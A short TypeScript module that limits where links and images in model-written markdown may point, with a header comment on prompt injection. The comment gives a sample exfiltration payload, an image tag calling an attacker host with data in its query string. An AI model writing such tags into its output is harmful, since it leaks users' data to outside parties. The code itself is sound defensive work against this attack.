// SPDX-License-Identifier: Apache-2.0

/**
 * What a link or an image in markdown may do, for text a model wrote. A prompt-injected run writes
 * `![](https://attacker/?d=…)`: an image loads on sight, so a transcript never loads a remote one,
 * and a link opens in the app only when it names a path of the app.
 */

/** A link that stays in the app: a hash or a single-slash path. Anything else leaves it. */
export function isInAppHref(href: string | undefined): boolean {
  if (!href) return true;
  if (href.startsWith("#")) return true;
  return href.startsWith("/") && !href.startsWith("//") && !href.startsWith("/\\");
}

/** An external link: a new tab that learns nothing of the app. */
export const EXTERNAL_LINK_PROPS = { target: "_blank", rel: "noopener noreferrer" } as const;
